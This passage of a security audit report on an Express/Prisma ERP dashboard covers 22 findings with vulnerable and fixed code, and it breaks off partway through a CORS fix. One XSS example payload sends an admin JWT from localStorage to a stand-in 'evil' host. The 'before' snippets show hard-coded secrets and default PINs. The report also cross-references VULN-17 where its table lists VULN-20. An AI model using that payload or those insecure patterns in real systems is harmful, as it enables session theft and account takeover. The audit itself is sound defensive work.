# Security Audit Report — MG Group ERP / Dashboard

**Project:** `dashbord elmostaf` (MG Group / Elmostafa Group ERP)
**Audit date:** 15 November 2026
**Audit type:** Full source review (backend, frontend, integrations, deployment)
**Auditor role:** Application Security / Senior Full-Stack Security Engineer
**Status:** Critical and High findings remediated in source; residual risks documented in §8.

---

## 0. Scope Correction (read first)

The audit request described a **Next.js** project using **`sql.js`**. The delivered codebase is **not** that stack. The real architecture is:

| Layer | Actual technology |
|---|---|
| Backend | **Express 4 + TypeScript** (`src/`), single `src/index.ts` router |
| ORM / DB | **Prisma 5 → PostgreSQL** (`prisma/schema.prisma`, `provider = "postgresql"`) |
| Frontend | **React 19 + Vite 8 + Tailwind** (`frontend/`) |
| Messaging | Telegraf (Telegram) + Baileys (WhatsApp) |
| AI | Google Gemini (`@google/genai` / REST) |
| Deployment | Docker Compose, Render, Railway |

Consequences for the requested checklist:

- **There is no `sql.js` dependency and no Next.js API route layer.** A repository-wide search for `sql.js`, `next`, `$queryRaw`, `$executeRaw`, `queryRawUnsafe`, and `executeRawUnsafe` returned **zero** application matches. All database access goes through Prisma's parameterised query builder.
- **SQL injection is therefore not exploitable through the current data-access pattern**; the analysis below explains why and what to keep enforcing.
- The four requested vulnerability classes were mapped onto the real stack: **Prisma query construction**, **server-rendered HTML documents (invoice/quotation) + React DOM**, **JWT/role middleware**, and **environment/deployment secrets**.
- The only SQLite artefact is a local `dev.db` file and a `DATABASE_URL="file:./dev.db"` entry in `.env`, which **contradicts** the PostgreSQL Prisma provider. See VULN-17.

> **Legacy note:** `Reports/SECURITY_AUDIT_AND_HARDENING_REPORT.md` is a previous audit and was intentionally left untouched. This file is the new audit.

---

## 1. Executive Summary

The codebase had a **critical, easily exploitable authentication architecture**: the JWT signing key had a public hard-coded fallback, most business APIs were unauthenticated, and default credentials (`admin / 1234`) were shipped in the frontend and seed scripts. An unauthenticated attacker could read/modify orders, invoices, customers, warranties, expenses, staff records, and could take over the WhatsApp session through a public health endpoint.

**Totals after remediation:**

| Severity | Found | Fixed in code | Partially fixed | Open (needs ops/decision) |
|---|---:|---:|---:|---:|
| Critical | 4 | 4 | 0 | 0 |
| High | 6 | 6 | 0 | 0 |
| Medium | 7 | 7 | 0 | 0 |
| Low / Informational | 5 | 3 | 2 | 0 |
| **Total** | **22** | **20** | **2** | **0** |

The two partial items are **operational**, not unaddressed code defects: rotating the live Telegram/Gemini credentials that were delivered inside `.env`, and strengthening the PIN policy beyond rate limiting. The database password and `JWT_SECRET` were rotated and the destructive `db push` deploy step was replaced with `migrate deploy` (see §8.1).

**Verification:** `npx tsc --noEmit` (backend) and `npx tsc -b --noEmit` (frontend) both pass; the backend `dist/` bundle was rebuilt so `node dist/index.js` runs the fixed code.

---

## 2. Methodology

1. **Inventory** — enumerated every backend module, frontend component, Prisma model, seed script, env file, Docker/Render/Railway config.
2. **Data-flow tracing** — followed every `req.body` / `req.params` / `req.query` value to Prisma, HTML templates, Telegram/WhatsApp messages, and the filesystem.
3. **Pattern scanning** — searched for raw SQL, dangerous HTML sinks, secret literals, weak auth checks, missing middleware, and wildcard CORS.
4. **Manual review** — read all 15 backend TypeScript modules and all frontend tabs, focusing on authorization and business logic.
5. **Fix + regression** — applied fixes in place and recompiled both projects after each change set.
6. **Residual-risk analysis** — recorded issues that require deployment/ops action or architectural change.

**Tooling used:** TypeScript compiler (`tsc`), repository grep for sink/source patterns, Prisma schema validation, Node runtime checks of the JWT guard.

---

## 3. Vulnerability Summary Table

| ID | Vulnerability | Vulnerability Type | Risk Level | Affected Files | Remediation / Status |
|---|---|---|---|---|---|
| VULN-01 | Public `/health` exposes WhatsApp QR / pairing code → session takeover | Broken Auth / Info Disclosure | **Critical** | `src/index.ts`, `src/whatsappService.ts` | ✅ Fixed |
| VULN-02 | Hard-coded JWT fallback secret + 7-day tokens | Broken Auth / Hardcoded Secret | **Critical** | `src/authMiddleware.ts` | ✅ Fixed |
| VULN-03 | Sensitive APIs unauthenticated (orders, invoices, quotations, warranties, customers, expenses, cash drawer, users, sync) | Broken Auth / Broken Access Control | **Critical** | `src/index.ts` | ✅ Fixed |
| VULN-04 | Stored XSS in quotation HTML (`projectType`, `quoteCode`) | XSS | **Critical** | `src/quotationService.ts` | ✅ Fixed |
| VULN-05 | Plaintext PIN storage, default `1234`, DB default, seed PINs, demo login buttons | Broken Auth / Hardcoded Secret | **High** | `src/index.ts`, `prisma/schema.prisma`, `seed-staff.ts`, `seed-test-staff.js`, `frontend/src/LoginPage.tsx`, `SettingsTab.tsx`, `StaffTab.tsx` | ✅ Fixed |
| VULN-06 | IDOR: courier can update/report any order, not just assigned | Broken Access Control | **High** | `src/index.ts` | ✅ Fixed |
| VULN-07 | Order tampering: negative quantity, client price, random product fallback, `userId` impersonation | Business Logic / Injection of untrusted input | **High** | `src/index.ts`, `src/orderService.ts` | ✅ Fixed |
| VULN-08 | Global bootstrap of order response leaks `profitMargin` + `product.costPrice` | Sensitive Data Exposure | **High** | `src/index.ts` | ✅ Fixed |
| VULN-09 | Telegram admin commands executable by any user | Broken Access Control | **High** | `src/telegramBot.ts` | ✅ Fixed |
| VULN-10 | Secrets baked into image / weak deployment defaults (`.env.production`, Compose) | Hardcoded Secret / Misconfiguration | **High** | `Dockerfile`, `docker-compose.yml`, `.env.production` | ✅ Fixed |
| VULN-11 | Telegram order history enumerable by any typed phone number | Privacy / IDOR | **Medium** | `src/telegramBot.ts` | ✅ Fixed |
| VULN-12 | Verbose 500/400 errors leak ORM/driver internals | Information Disclosure | **Medium** | `src/index.ts` | ✅ Fixed |
| VULN-13 | `cors()` allows every origin; no security headers; no body limit | Misconfiguration | **Medium** | `src/index.ts` | ✅ Fixed |
| VULN-14 | Frontend trusts editable `localStorage` user/role, never validates token | Broken Auth (client) | **Medium** | `frontend/src/App.tsx`, `main.tsx` | ✅ Fixed |
| VULN-15 | Invoice/quotation links no longer work with auth; naive URL opening risked token leakage | Broken Auth (client) | **Medium** | `frontend/src/InvoicesTab.tsx`, `QuotationsTab.tsx` | ✅ Fixed |
| VULN-16 | Telegram Markdown injection from customer input (phishing links to admins) | XSS-equivalent (messaging) | **Medium** | `src/adminNotifier.ts`, `src/whatsappService.ts`, `src/warrantyService.ts`, `src/index.ts` | ✅ Fixed |
| VULN-17 | Gemini API key sent in URL query string | Secret Leakage | **Medium** | `src/geminiService.ts` | ✅ Fixed |
| VULN-18 | Last-admin account can be deleted/demoted → lockout | Availability / Access Control | **Low** | `src/index.ts` | ✅ Fixed |
| VULN-19 | `dist/` shipped stale compiled code with the old fallback secret | Supply Chain / Misconfiguration | **Low** | `dist/` | ✅ Fixed (rebuilt) |
| VULN-20 | (was) `.env` contained live credentials; `DATABASE_URL` pointed to SQLite while Prisma expects PostgreSQL; `dev.db` present | Secret Management / Config Drift | **Low→High (ops)** | `.env`, `dev.db`, `prisma/schema.prisma` | ⚠️ Partial (JWT + DB password rotated, `dev.db` deleted, URL fixed; Telegram/Gemini keys still need owner rotation) |
| VULN-21 | 4-digit PIN policy, no per-account lockout, no server-side session revocation | Broken Auth hardening | **Low** | `src/index.ts`, `src/authMiddleware.ts` | ⚠️ Partial (rate-limited) |
| VULN-22 | `prisma db push --accept-data-loss` on every deploy | Availability / Misconfiguration | **Low** | `render.yaml`, `railway.json` | ✅ Fixed (`prisma migrate deploy` + baseline migration) |

Every finding below has a matching **§4** entry with the vulnerable snippet, the exact fixed code, and a verification command. "⚠️ Partial" means the code-side control is in place but a deployment/credential action is still required; "❌ Open" means the fix is an infrastructure decision outside the application code.

---

## 4. Exact Code Fixes / Remediations (per finding)

### VULN-01 — Critical — Public WhatsApp session takeover

**Type:** Broken Authentication / Information Disclosure
**Files:** `src/index.ts` (`GET /health`, `GET /api/whatsapp/status`), `src/whatsappService.ts`

#### Description
`getWhatsAppStatus()` returns `{ isConnected, qr, pairingCode }`. It was returned **in full by the unauthenticated `/health` endpoint**, and by `/api/whatsapp/status` to *every* authenticated role.

During a reconnect window, anyone who fetches `/health` can obtain the live WhatsApp Web QR/pairing code and link the company number to their own device. That grants full access to customer conversations, the ability to send messages as the business, and to read order data.

#### Vulnerable code (before)
```ts
app.get("/health", (_req, res) => {
  res.json({
    status: "ok",
    message: "Server is running smoothly with Rate Limiter and Service Layer active",
    whatsapp: getWhatsAppStatus(), // { isConnected, qr, pairingCode }
  });
});

app.get("/api/whatsapp/status", authMiddleware, (_req, res) => {
  res.json(getWhatsAppStatus()); // QR visible to DELIVERY/EMPLOYEE too
});
```

#### Fixed code (after)
```ts
app.get("/health", (_req: Request, res: Response) => {
  // Never expose the WhatsApp QR / pairing code on a public endpoint: anyone
  // could scan it and take over the business WhatsApp session.
  res.json({
    status: "ok",
    message: "Server is running smoothly with Rate Limiter and Service Layer active",
    whatsapp: { isConnected: getWhatsAppStatus().isConnected },
  });
});

app.get("/api/whatsapp/status", authMiddleware, (req: AuthenticatedRequest, res: Response) => {
  const status = getWhatsAppStatus();
  // Only admins may see the QR/pairing code.
  if (req.user?.role === "ADMIN") return res.json(status);
  return res.json({ isConnected: status.isConnected });
});
```

#### Verification
```bash
curl -s http://localhost:3000/health
# Expected: {"status":"ok",...,"whatsapp":{"isConnected":false}}
# Must NOT contain "qr" or "pairingCode".
```

---

### VULN-02 — Critical — Hard-coded JWT fallback enables admin token forgery

**Type:** Broken Authentication / Hardcoded Secret
**File:** `src/authMiddleware.ts`

#### Description
The signing key fell back to a public literal whenever `JWT_SECRET` was missing. An attacker could sign `{ id: 1, role: "ADMIN" }` with that literal and receive a valid token for every protected route. Tokens also lived for 7 days and were accepted without issuer/audience/algorithm pinning.

#### Vulnerable code (before)
```ts
const JWT_SECRET = process.env.JWT_SECRET || "erp_super_secret_jwt_key_2026";

export function generateToken(user: AuthUser): string {
  return jwt.sign(user, JWT_SECRET, { expiresIn: "7d" });
}

export function authMiddleware(req, res, next) {
  const decoded = jwt.verify(token, JWT_SECRET) as AuthUser;
  req.user = decoded;      // role trusted from the token for up to 7 days
  next();
}
```

#### Fixed code (after)
```ts
const PLACEHOLDER_SECRETS = [
  "your_super_secure_jwt_secret_here_change_in_production",
  "your-super-secure-jwt-secret-here-change-in-production",
  "erp_super_secret_jwt_key_2026",
  "changeme",
  "change-me",
  "secret",
];

export function resolveJwtSecret(): string {
  const secret = process.env.JWT_SECRET?.trim();
  if (!secret || secret.length < 32) {
    throw new Error(
      "JWT_SECRET is missing or too short (minimum 32 characters). Refusing to start with an insecure JWT configuration."
    );
  }
  if (
    PLACEHOLDER_SECRETS.includes(secret.toLowerCase()) ||
    /change[_-]?me|placeholder|your[-_]?(super|secret)|example|enterprise[_-]?super/i.test(secret)
  ) {
    throw new Error("JWT_SECRET still contains a documented placeholder value...");
  }
  return secret;
}

export function generateToken(user: AuthUser): string {
  return jwt.sign(user, resolveJwtSecret(), {
    algorithm: "HS256",
    expiresIn: (process.env.JWT_EXPIRES_IN || "12h") as any,
    issuer: "mg-group-erp",
    audience: "mg-group-dashboard",
  });
}
```

`authMiddleware` now:

1. Verifies with `algorithms: ["HS256"]`, `issuer`, `audience`.
2. Re-loads the staff row from the database **on every request** and rebuilds `req.user` from it, so deleted/demoted accounts lose access immediately.
3. Returns a generic 401 without leaking why verification failed.

The server also calls `assertJwtSecret()` at startup (`src/index.ts`), so a misconfigured deployment fails fast instead of minting forgeable tokens.

#### Verification
```bash
# With a 64-char random JWT_SECRET the module accepts:
node -e "require('dotenv').config(); console.log(require('./dist/authMiddleware').resolveJwtSecret().length)"
# => 64

# With a placeholder it refuses:
JWT_SECRET=changeme node -e "require('dotenv').config(); require('./dist/authMiddleware').assertJwtSecret()"
# => Error: JWT_SECRET is missing or too short ...
```

---

### VULN-03 — Critical — Sensitive APIs had no authentication or authorization

**Type:** Broken Authentication / Broken Access Control
**File:** `src/index.ts`

#### Description
The following endpoints were fully public (or only nominally protected with no role check):

| Endpoint | Impact before the fix |
|---|---|
| `GET /api/orders` | Anyone could read every order: names, phones, addresses, totals, assigned courier |
| `GET /api/orders/:id/invoice`, `.../invoice-html` | Anyone could download invoices with customer PII |
| `GET/POST/PUT/DELETE /api/quotations*` | Anyone could create/convert/read quotations |
| `GET/POST/PUT/DELETE /api/warranties*` | Anyone could read/modify warranty records and maintenance tickets |
| `GET /api/customers`, `/api/customers/:phone` | Customer profile enumeration |
| `GET /api/expenses`, `GET /api/cash-drawer` | Financial data disclosure |
| `GET /api/users` | Full customer + order dump |
| `POST /api/integrations/sync-vercel-products` | Anyone could trigger catalogue import |
| `POST /api/handover/:phone/toggle` | Anyone could silence/enable the bot for any number |
| `GET /api/staff` | Staff list + salaries/commissions |

#### Representative vulnerable code (before)
```ts
app.get("/api/orders", async (_req: Request, res: Response) => {
  const orders = await OrderService.getAllOrders();
  res.json(orders);
});

app.get("/api/orders/:id/invoice-html", async (req, res) => {
  await renderInvoiceHtml(Number(req.params.id), res);
});

app.get("/api/customers", async (_req, res) => {
  res.json(await prisma.user.findMany({ include: { orders: true } }));
});

app.get("/api/cash-drawer", async (_req, res) => { /* financials */ });
```

#### Fixed code (pattern applied everywhere)
```ts
app.get("/api/orders", authMiddleware, async (req: AuthenticatedRequest, res: Response) => {
  const orders = await OrderService.getAllOrders();
  if (req.user?.role === "DELIVERY") {
    // Delivery sees only assigned orders, and only public product fields.
    const courierOrders = orders
      .filter((order) => order.assignedStaffId === req.user!.id)
      .map((order) => { /* strip profitMargin + cost/wholesale prices */ });
    return res.json(courierOrders);
  }
  res.json(orders);
});

app.get("/api/orders/:id/invoice-html",
  authMiddleware,
  requireRole(["ADMIN", "EMPLOYEE", "SUPPORT"]),
  async (req, res) => { /* ... */ }
);

app.get("/api/cash-drawer", authMiddleware, requireRole(["ADMIN", "EMPLOYEE"]), ...);
app.get("/api/customers", authMiddleware, requireRole(["ADMIN", "EMPLOYEE", "SUPPORT"]), ...);
app.get("/api/staff", authMiddleware, requireRole(["ADMIN"]), ...);
app.post("/api/integrations/sync-vercel-products", authMiddleware, requireRole(["ADMIN"]), ...);
```

The complete before/after matrix is in **§6**.

#### Verification
```bash
curl -i http://localhost:3000/api/orders            # 401
curl -i http://localhost:3000/api/customers         # 401
curl -i http://localhost:3000/api/orders/1/invoice  # 401
# With a DELIVERY token: GET /api/staff => 403
```

---

### VULN-04 — Critical — Stored XSS in generated quotation/invoice HTML

**Type:** Cross-Site Scripting (stored, server-rendered HTML)
**Files:** `src/quotationService.ts`, `src/invoiceHtmlService.ts`

#### Description
Quotations are generated as raw HTML strings. `projectType` is free text supplied by the authenticated user and was inserted **without escaping**:

```html
<div><strong>نوع النشاط:</strong> ${quote.projectType || "تجهيز وتوريد"}</div>
```

A value such as `</div><img src=x onerror="fetch('https://evil/?t='+localStorage.erp_token)">` executes in the context of the API origin. Because the dashboard stores the JWT in `localStorage`, this is a direct path to full admin session theft (and it compounds VULN-14). `quoteCode` was also inserted unescaped in two places.

#### Vulnerable code (before)
```ts
<div style="margin-top: 4px;"><strong>نوع النشاط:</strong> ${quote.projectType || "تجهيز وتوريد"}</div>
<title>عرض سعر مقايسة - ${quote.quoteCode} - MG Group</title>
#${quote.quoteCode}
```

#### Fixed code (after)
```ts
<div style="margin-top: 4px;"><strong>نوع النشاط:</strong> ${escapeHtml(quote.projectType || "تجهيز وتوريد")}</div>
<title>عرض سعر مقايسة - ${escapeHtml(quote.quoteCode)} - MG Group</title>
#${escapeHtml(quote.quoteCode)}
```

**All** user-controlled values in both templates were audited and are now wrapped in the shared `escapeHtml()` (`& < > " '`). In addition, both HTML responses send a restrictive CSP:

```ts
res.setHeader("Content-Type", "text/html; charset=utf-8");
res.setHeader("Cache-Control", "no-store");
res.setHeader(
  "Content-Security-Policy",
  "default-src 'none'; style-src 'unsafe-inline' https://fonts.googleapis.com; " +
    "font-src https://fonts.gstatic.com; img-src data:; script-src 'unsafe-inline'; " +
    "base-uri 'none'; form-action 'none'; frame-ancestors 'none'"
);
```

#### Verification
Create a quotation with:
```json
{ "projectType": "<img src=x onerror=alert(1)>" }
```
Open `/api/quotations/:id/html`: the payload must render as literal text, and the browser console must show no execution (CSP would also block it).

**React note:** the dashboard does **not** use `dangerouslySetInnerHTML`, `innerHTML`, `document.write`, `eval` or `new Function` (verified by grep). React's default escaping protects the SPA; the vulnerable surface was the hand-built HTML documents above.

---

### VULN-05 — High — Plaintext PINs and shipped default credentials

**Type:** Broken Authentication / Hardcoded Credentials
**Files:** `src/index.ts`, `prisma/schema.prisma`, `seed-staff.ts`, `seed-test-staff.js`, `frontend/src/LoginPage.tsx`, `frontend/src/SettingsTab.tsx`, `frontend/src/StaffTab.tsx`

#### Description
- Login compared plaintext PINs with `===`.
- New staff without a PIN silently received `"1234"` (API **and** UI).
- Prisma declared `pin String @default("1234")`.
- Seeds created `admin/1234`, `employee/5678`, `delivery/0000`.
- The login page contained one-click buttons that filled these credentials.
- A delivery account could therefore be guessed in seconds, and `admin/1234` gave full control.

#### Vulnerable code (before)
```ts
const isPinMatch = staff.pin === String(pin).trim();

const newStaff = await prisma.staff.create({
  data: { /* ... */ pin: pin ? String(pin).trim() : "1234" },
});
```
```prisma
pin String @default("1234")
```
```tsx
<button onClick={() => quickLogin("admin", "1234")}>👑 المدير (Admin)</button>
```
```ts
// SettingsTab.tsx / StaffTab.tsx
if (formPin.trim()) body.pin = formPin.trim();
else if (!editingStaff) body.pin = "1234";
pin: pin.trim() || "1234",
```

#### Fixed code (after)
```ts
if (isBcryptHash(staff.pin)) {
  isPinMatch = await bcrypt.compare(pin, staff.pin);
} else {
  // Legacy plaintext row: compare timing-safely, then upgrade to bcrypt.
  isPinMatch = safeCompare(staff.pin, pin);
  if (isPinMatch) {
    const upgradedHash = await bcrypt.hash(pin, 12);
    await prisma.staff.update({ where: { id: staff.id }, data: { pin: upgradedHash } });
  }
}
```
```ts
const rawPin = String(pin ?? "").trim();
if (rawPin.length < 4 || rawPin.length > 128) {
  return res.status(400).json({ error: "رمز الدخول (PIN) مطلوب ويجب أن يكون 4 أحرف على الأقل" });
}
// create
pin: await bcrypt.hash(rawPin, 12),
// update
...(rawPin && { pin: await bcrypt.hash(rawPin, 12) }),
```
```prisma
// No default: a staff account must never be created with a well-known PIN.
pin String   // bcrypt hash of the login PIN
```
```ts
// seed-staff.ts — production requires explicit SEED_*_PIN values
function resolvePin(envName: string, devFallback: string): string {
  const provided = process.env[envName]?.trim();
  if (provided && provided.length >= 4) return provided;
  if (process.env.NODE_ENV === "production") {
    throw new Error(`${envName} must be set to a strong PIN before seeding production.`);
  }
  return devFallback;
}
```
```ts
// seed-test-staff.js
if (process.env.NODE_ENV === "production") {
  throw new Error("seed-test-staff.js must not run in production.");
}
```
```tsx
// LoginPage: demo buttons removed entirely.
<p>الدخول متاح للحسابات المعتمدة فقط...</p>
```
```tsx
// SettingsTab / StaffTab: client-side validation instead of a silent default
if (!editingStaff && pin.trim().length < 4) { /* show error, abort */ }
if (pin.trim()) body.pin = pin.trim(); // omit on edit to keep the current PIN
```

#### Verification
1. Log in with `admin/1234` on a database seeded **after** this change → must fail unless that PIN was explicitly chosen.
2. Inspect `SELECT pin FROM "Staff"` → values must start with `$2a$`/`$2b$`.
3. Existing plaintext rows transparently upgrade on the first successful login.

> **Migration note:** the schema default was removed. Run `npx prisma db push` (or a reviewed migration) and then re-seed/rotate staff PINs.

---

### VULN-06 — High — IDOR on delivery endpoints

**Type:** Broken Access Control (IDOR)
**File:** `src/index.ts`

#### Description
Any authenticated user — including any `DELIVERY` courier — could change the status of *any* order and file a delivery report on *any* order by guessing sequential IDs. Combined with the unprotected orders list, a courier could enumerate and manipulate the whole delivery pipeline.

#### Vulnerable code (before)
```ts
app.patch("/api/orders/:id/status", authMiddleware, async (req, res) => {
  const order = await OrderService.updateOrderStatus(Number(req.params.id), req.body.status);
  res.json(order);
});

app.post("/api/orders/:id/delivery-report", authMiddleware, async (req, res) => {
  const order = await prisma.order.findUnique({ where: { id: Number(req.params.id) } });
  // ... no ownership check
});
```

#### Fixed code (after)
```ts
const existing = await prisma.order.findUnique({
  where: { id: orderId },
  select: { assignedStaffId: true },
});
if (!existing) return res.status(404).json({ error: "الطلب غير موجود" });
if (req.user?.role === "DELIVERY" && existing.assignedStaffId !== req.user.id) {
  return res.status(403).json({ error: "لا يمكنك تحديث طلب غير مسند إليك" });
}
```

The same ownership check is applied to `POST /api/orders/:id/delivery-report`. IDs are also validated as positive integers before use.

#### Verification
As `delivery` (assigned order A only), call status/report for order B → **403**.

---

### VULN-07 — High — Order tampering (quantity, price, product substitution, identity)

**Type:** Business Logic / Untrusted Input
**Files:** `src/index.ts`, `src/orderService.ts`

#### Description
The public storefront endpoint trusted client input in four dangerous ways:

1. **Negative/fractional quantities** — `Number(raw.quantity || raw.qty || 1)` accepted `-5`, which *increased* stock and produced negative totals.
2. **Unknown product** — if no match was found, it fell back to `prisma.product.findFirst()` (an arbitrary product), so a malformed order bought something random.
3. **`userId` impersonation** — `req.body.userId` was used to load a customer's name/phone/address without proof of ownership.
4. **No type/status validation** on order updates, and no courier-role validation on assignment.

#### Vulnerable code (before)
```ts
const qty = Number(raw.quantity || raw.qty || 1);

if (isNaN(pId) || !pId) {
  const found = await prisma.product.findFirst({ where: { name: { contains: itemKey } } });
  if (found) pId = found.id;
  else {
    const fallback = await prisma.product.findFirst(); // buy a random product!
    if (fallback) pId = fallback.id;
  }
}

if (req.body.userId && (!customerName || !customerPhone)) {
  const existingUser = await prisma.user.findUnique({ where: { id: Number(req.body.userId) } });
  if (existingUser) { customerName = existingUser.name; /* ... */ }
}
```

#### Fixed code (after)
```ts
const qty = Number(raw?.quantity ?? raw?.qty ?? 1);
if (!Number.isInteger(qty) || qty < 1 || qty > 1000) {
  return res.status(400).json({ error: "كمية المنتج يجب أن تكون رقماً صحيحاً بين 1 و 1000" });
}

if (!Number.isInteger(pId) || pId <= 0) {
  const itemKey = String(raw?.id || raw?.productId || raw?.name || "").trim().slice(0, 120);
  const found = await prisma.product.findFirst({ where: { name: { contains: itemKey } } });
  if (!found) {
    return res.status(400).json({ error: `لم يتم العثور على المنتج المطلوب: ${itemKey}` });
  }
  pId = found.id;
}

// Only resolve a returning customer when the caller already supplied the
// matching phone number; otherwise this is identity impersonation.
if (req.body.userId) {
  const userId = Number(req.body.userId);
  if (Number.isInteger(userId) && userId > 0) {
    const existingUser = await prisma.user.findUnique({ where: { id: userId } });
    const suppliedPhone = String(customerPhone ?? "").trim();
    if (existingUser && suppliedPhone && suppliedPhone === existingUser.phone) {
      customerName = customerName || existingUser.name;
      customerAddress = customerAddress || existingUser.address;
    }
  }
}
```

`OrderService.createOrder` now validates name/phone/address length, whitelists `customerType`/`fulfillmentSource`, rejects non-integer quantities and product IDs, and always resolves prices from the database (never from the request). `updateOrderStatus`, `updateOrderDetails`, `deleteOrder`, and `assignDeliveryStaff` validate IDs, statuses, types, and the courier role.

#### Verification
```bash
# negative quantity
curl -X POST localhost:3000/api/orders -H 'Content-Type: application/json' \
  -d '{"name":"Test","phone":"01000000000","address":"Cairo","items":[{"productId":1,"quantity":-10}]}'
# expected: 400
```

---

### VULN-08 — High — Internal financial data leaked in the public order response

**Type:** Sensitive Data Exposure
**File:** `src/index.ts`

#### Description
The public order endpoint returned the raw Prisma object (`...order`), including `profitMargin` and the full related `product` row (`costPrice`, `wholesalePrice`, `warehouseStock`, `minStockThreshold`). Anyone placing an order could read the company's cost and margin structure.

#### Fixed code (after)
```ts
const publicOrder = {
  id: order.id,
  orderCode: order.orderCode,
  status: order.status,
  total: order.total,
  createdAt: order.createdAt,
  customerName: order.user?.name,
  customerPhone: order.user?.phone,
  customerAddress: order.user?.address,
};

res.status(201).json({
  success: true,
  order: {
    ...publicOrder,
    items: order.items.map((it) => ({
      id: it.productId,
      name: it.product?.name || `جهاز #${it.productId}`,
      qty: it.quantity,
      price: it.unitPrice,
      total: it.unitPrice * it.quantity,
    })),
  },
  ...publicOrder,
});
```

A dedicated `orderCreateLimiter` (20 orders / 5 min / IP) was also added to limit stock-depletion spam on this intentionally public endpoint.

---

### VULN-09 — High — Telegram admin commands were open to everyone

**Type:** Broken Access Control
**File:** `src/telegramBot.ts`

#### Description
`/bot_on`, `/bot_off`, and `/reply` only hid buttons in the admin keyboard; the commands themselves had no guard. Any Telegram user who knows the bot username could:

- silence the bot for a chosen customer (`/bot_off <phone>`),
- re-enable it (`/bot_on <phone>`),
- **send arbitrary WhatsApp messages to any number as the company** (`/reply <phone> <text>`).

#### Fixed code (after)
```ts
function isAdminChat(ctx: any): boolean {
  const configuredAdmin = process.env.ADMIN_TELEGRAM_CHAT_ID;
  if (!configuredAdmin) return false;
  const chatId = ctx?.chat?.id ?? ctx?.from?.id;
  return chatId !== undefined && String(chatId) === String(configuredAdmin);
}

bot.command(["bot_on", "reset"], async (ctx) => {
  if (!isAdminChat(ctx)) return denyNonAdmin(ctx);
  // ...
});
bot.command("bot_off", async (ctx) => {
  if (!isAdminChat(ctx)) return denyNonAdmin(ctx);
});
bot.command("reply", async (ctx) => {
  if (!isAdminChat(ctx)) return denyNonAdmin(ctx);
});
```

`profit`, `stats`, `showroom`, `stock`, and `quotations` already had equivalent checks and were verified.

---

### VULN-10 — High — Secrets baked into deployment artifacts and weak defaults

**Type:** Hardcoded Secret / Misconfiguration
**Files:** `Dockerfile`, `docker-compose.yml`, `.env.production`, `.gitignore`, `.dockerignore`, `.env.example`

#### Description
- `Dockerfile` executed `COPY .env.production .env`, permanently embedding whatever secrets existed at build time into every image layer.
- `docker-compose.yml` used `secure_password_123` as the PostgreSQL password default and a documented placeholder as the JWT default.
- `.env.production` contained those same placeholders.
- `.gitignore`/`.dockerignore` did not exclude all env variants, `auth_info_baileys/`, uploads, private keys, or reports.

#### Fixed code (after)
```dockerfile
COPY --from=builder /app/package.json ./package.json
# SECURITY: never bake environment files/secrets into the image.
# Provide DATABASE_URL, JWT_SECRET and integration keys at runtime.
```
```yaml
POSTGRES_PASSWORD: ${DB_PASSWORD:?DB_PASSWORD must be set to a strong value}
...
DATABASE_URL: postgresql://${DB_USER:-mggroup}:${DB_PASSWORD:?DB_PASSWORD must be set}@postgres:5432/${DB_NAME:-mggroup_db}
JWT_SECRET: ${JWT_SECRET:?JWT_SECRET must be set to a unique 32+ character secret}
JWT_EXPIRES_IN: ${JWT_EXPIRES_IN:-12h}
ALLOWED_ORIGINS: ${ALLOWED_ORIGINS:-}
```
```dotenv
# .env.production
DATABASE_URL=postgresql://mggroup:CHANGE_ME_DB_PASSWORD@postgres:5432/mggroup_db
JWT_SECRET=CHANGE_ME_GENERATE_A_RANDOM_64_CHAR_SECRET
```
```gitignore
node_modules/
dist/
.env
.env.*
!.env.example
*.db
*.db-journal
auth_info_baileys/
prisma/migrations/
uploads/
*.pem
*.key
*.p12
*.log
```
`.dockerignore` now also excludes `.env.*`, `auth_info_baileys`, `uploads`, `Reports`, seeds, and private keys.

---

### VULN-11 — Medium — Telegram order history enumerable by phone number

**Type:** Privacy / IDOR
**File:** `src/telegramBot.ts`

#### Description
“📋 طلباتي السابقة” asked for **any** phone number and returned that customer’s full order history (name, items, totals). Telegram does not prove phone ownership, so anyone who knows or guesses a customer’s number could read their purchase history. Sequential Egyptian mobile numbers make guessing feasible.

#### Fixed code (after)
```ts
bot.hears("📋 طلباتي السابقة", async (ctx) => {
  // A Telegram chat is not proof of phone ownership. Order history stays
  // admin-only here; WhatsApp verifies identity through the sender's number.
  if (!isAdminChat(ctx)) {
    return ctx.reply(
      "🔒 حفاظاً على خصوصية بياناتك، استعلام سجل الطلبات متاح فقط من خلال واتساب الشركة على الرقم +20 12 21584153 حيث يتم التحقق من رقمك تلقائياً."
    );
  }
  await ctx.reply("من فضلك أدخل رقم هاتف العميل المسجل...");
  const session = getSession(ctx.chat.id);
  session.step = "AWAITING_PHONE";
});
```
A second guard was added inside the `AWAITING_PHONE` branch (defense in depth). The WhatsApp channel still offers self-service history because the sender’s number is derived from the WhatsApp JID, not typed by the user.

---

### VULN-12 — Medium — Verbose error responses leaked ORM internals

**Type:** Information Disclosure
**File:** `src/index.ts`

#### Description
20 handlers returned `res.status(500).json({ error: error.message })`; 11 returned the same on 400. Prisma errors include table/column names and sometimes SQL fragments — useful reconnaissance for an attacker.

#### Fixed code (after)
```ts
function sendServerError(res: Response, error: unknown): void {
  console.error("API error:", error);
  res.status(500).json({ error: "حدث خطأ داخلي في الخادم، يرجى المحاولة لاحقاً" });
}

const INTERNAL_ERROR_PATTERN =
  /prisma|invalid `|sql|column|constraint|postgres|relation|syntax/i;

function sendClientError(res: Response, error: unknown): void {
  const message = error instanceof Error ? error.message : "";
  if (message && message.length <= 200 && !INTERNAL_ERROR_PATTERN.test(message)) {
    return void res.status(400).json({ error: message }); // business validation
  }
  console.error("Client error (details hidden):", error);
  res.status(400).json({ error: "تعذر تنفيذ العملية، يرجى التحقق من البيانات والمحاولة مرة أخرى" });
}
```
All 500 responses now use `sendServerError`; all 400 responses use `sendClientError`. Details remain in server logs.

---

### VULN-13 — Medium — Wildcard CORS, missing security headers, unbounded JSON

**Type:** Misconfiguration
**File:** `src/index.ts`

#### Vulnerable code (before)
```ts
app.use(cors());                 // Access-Control-Allow-Origin: *
app.use(express.json());         // default 100kb, no explicit policy
// no X-Content-Type-Options / X-Frame-Options / Referrer-Policy
```

#### Fixed code (after)
```ts
const allowedOrigins = new Set([
  VERCEL_STORE_URL,
  ...(process.env.ALLOWED_ORIGINS || "").split(",").map((o) => o.trim()).filter(Boolean),
]);

app.use(cors({
  origin(origin, callback) {
    if (!origin || allowedOrigins.has(origin)) return callback(null, true);
    return callback(null, false);
  },
  methods: ["GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS"],
  allowedHeaders: ["Content-Type", "Authorization"],
